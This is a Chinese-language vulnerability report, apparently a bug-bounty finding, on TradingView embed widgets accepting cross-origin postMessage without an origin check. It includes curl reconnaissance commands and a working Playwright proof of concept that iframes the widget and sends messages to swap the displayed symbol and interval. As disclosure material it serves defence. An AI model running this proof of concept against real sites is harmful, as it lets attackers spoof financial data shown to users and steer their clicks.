# TradingView embed-widget postMessage 缺 origin/source 校验

## 结论
`www.tradingview.com/embed-widget/*` 的 `window.addEventListener("message", …)` 处理器只比对 `e.data.name`，不校验 `event.origin` / `event.source`，且这些页面没有 `X-Frame-Options`、CSP 里也没有 `frame-ancestors`。因此任意源只要拿到该 widget 窗口引用（自己 iframe 嵌入，或 window.open 打开一个嵌入了该 widget 的站点后访问 frames 索引），就能投递 `set-symbol` / `set-interval` 改写组件显示的品种与周期，并影响其点击跳转目标（window.open 到对应 symbols 页）。

边界：payload 走 textContent / 属性 sink 并被转义为文本，未升级为存储型 XSS / 会话劫持；对象型 payload 触发 TypeError（Cannot convert object to primitive value）。故 severity=low，属「组件内容篡改」类 gadget。

## 前置
- embed-widget 页可匿名访问（无需登录）
- 无 X-Frame-Options / 无 CSP frame-ancestors（任意源可 iframe）；注意 www 主站是 `frame-ancestors 'none'`，必须打 embed-widget 子路径
- 攻击页能 iframe 该 widget，或经 window.open 持有其窗口引用

## 静态定位（两个请求）
```bash
# 1) 响应头：确认无 XFO / frame-ancestors
curl -sD- -o /dev/null 'https://www.tradingview.com/embed-widget/mini-symbol-overview/?symbol=NASDAQ%3AAAPL' | grep -iE 'x-frame|content-security'

# 2) 页面内联处理器：只有 name 判断，没有 origin 校验
curl -s 'https://www.tradingview.com/embed-widget/mini-symbol-overview/?symbol=NASDAQ%3AAAPL' \
  | grep -n 'addEventListener("message"'
#   → window.addEventListener("message",o,!1)
#   o 内仅 o.data.name===SetSymbol ⇒ t.setAttribute("symbol", e.symbol)

# 3) 入口 bundle（advanced-chart 变体）
curl -s 'https://tradingview-widget.com/static/bundles/embed/embed_advanced_chart.<hash>.js' \
  | grep -oE 'function i\(i\)\{i\.data[^}]{0,120}' | head
#   → function i(i){i.data&&i.data.name&&i.data.name===e&&t(i.data.data)}  + window.addEventListener("message",i,!1)
#   et(tt.SetSymbol, e=>{…Xs.setSymbol(e.symbol)}) / et(tt.SetInterval, e=>{…Xs.setResolution(e.interval)})
```

## 动态复现（Playwright headless，父页任意 origin）
```python
from playwright.sync_api import sync_playwright

WIDGET = "https://www.tradingview.com/embed-widget/mini-symbol-overview/?symbol=NASDAQ%3AAAPL"
ATTACK = """<!doctype html><meta charset=utf-8>
<iframe id=f src="%s" width=800 height=400></iframe>
<script>
async function run(){
  const f = document.getElementById('f');
  await new Promise(r=>setTimeout(r,6000));           // 等 widget 内部初始化
  const w = f.contentWindow;
  w.postMessage({name:'set-symbol', data:{symbol:'NASDAQ:TSLA'}}, '*');
  await new Promise(r=>setTimeout(r,2500));
  w.postMessage({name:'set-interval', data:{interval:'5'}}, '*');
  await new Promise(r=>setTimeout(r,1500));
  w.postMessage({name:'set-symbol', data:{symbol:'<b>tvpMARK</b>'}}, '*');  // 边界测试
}
run();
</script>""" % WIDGET

with sync_playwright() as p:
    b = p.chromium.launch(headless=True)
    page = b.new_page()
    reqs = []
    page.on("request", lambda r: reqs.append(r.url))
    page.goto("about:blank"); page.set_content(ATTACK)
    page.wait_for_timeout(12000)
    for fr in page.frames:
        print(fr.url[:70], fr.evaluate("()=>{const e=document.querySelector('tv-mini-chart');return e&&e.getAttribute('symbol')}"))
    print([u for u in reqs if 'symbol-logo' in u])
    b.close()
```

## 判据（缺一不成立）
1. `tv-mini-chart` 的 `symbol` 属性由 `NASDAQ:AAPL` 变为 `NASDAQ:TSLA`
2. 网络层出现 `https://s3-symbol-logo.tradingview.com/tesla.svg`（数据真的换了）
3. 在 iframe 内点击 `.desc` → `window.open("https://www.tradingview.com/symbols/NASDAQ-TSLA/?utm_source=…&utm_medium=widget_new&utm_campaign=mini-chart&exchange=NASDAQ","_blank","noopener,noreferrer")`（篡改后的品种流入跳转链路，仍是同源目标域）
4. 边界：投递 `symbol='<b>tvpMARK</b>'` 后 DOM 只出现字面文本（含 `aria-label="More options for <b>tvpMARK</b>"`），`#tvpimg`/`#tvpsvg` 计数为 0 ⇒ 未升级为 HTML 注入 / XSS

## 失败常见原因
- 打了 www 主站而非 `/embed-widget/*`：主站 `frame-ancestors 'none'`，iframe 直接被拦
- 消息名大小写/格式不对：必须是 `{name:'set-symbol', data:{symbol:'EXCHANGE:TICKER'}}`、`{name:'set-interval', data:{interval:'5'}}`
- 发送过早：widget 内部还会再套一层 iframe，需等 6s 左右（或轮询 `frames`）
- 事件被发到外层 iframe 但内部尚未挂载监听 → 无反应；改用 `page.frames` 里 url 含 embed-widget 的 frame 投递
- 用对象 payload 会抛 `TypeError: Cannot convert object to primitive value`，这不是漏洞不成立，属正常边界

## 影响与上限
跨源可控任何嵌入 TradingView widget 的站点所显示的交易品种/周期（视觉欺骗、诱导点击到攻击者选的 symbol 页）。widget 的 outgoing `window.parent.postMessage({name,...},"*")` 仅含 widget 事件与公开 quoteUpdate，无 cookie / auth_token，因此不构成会话劫持。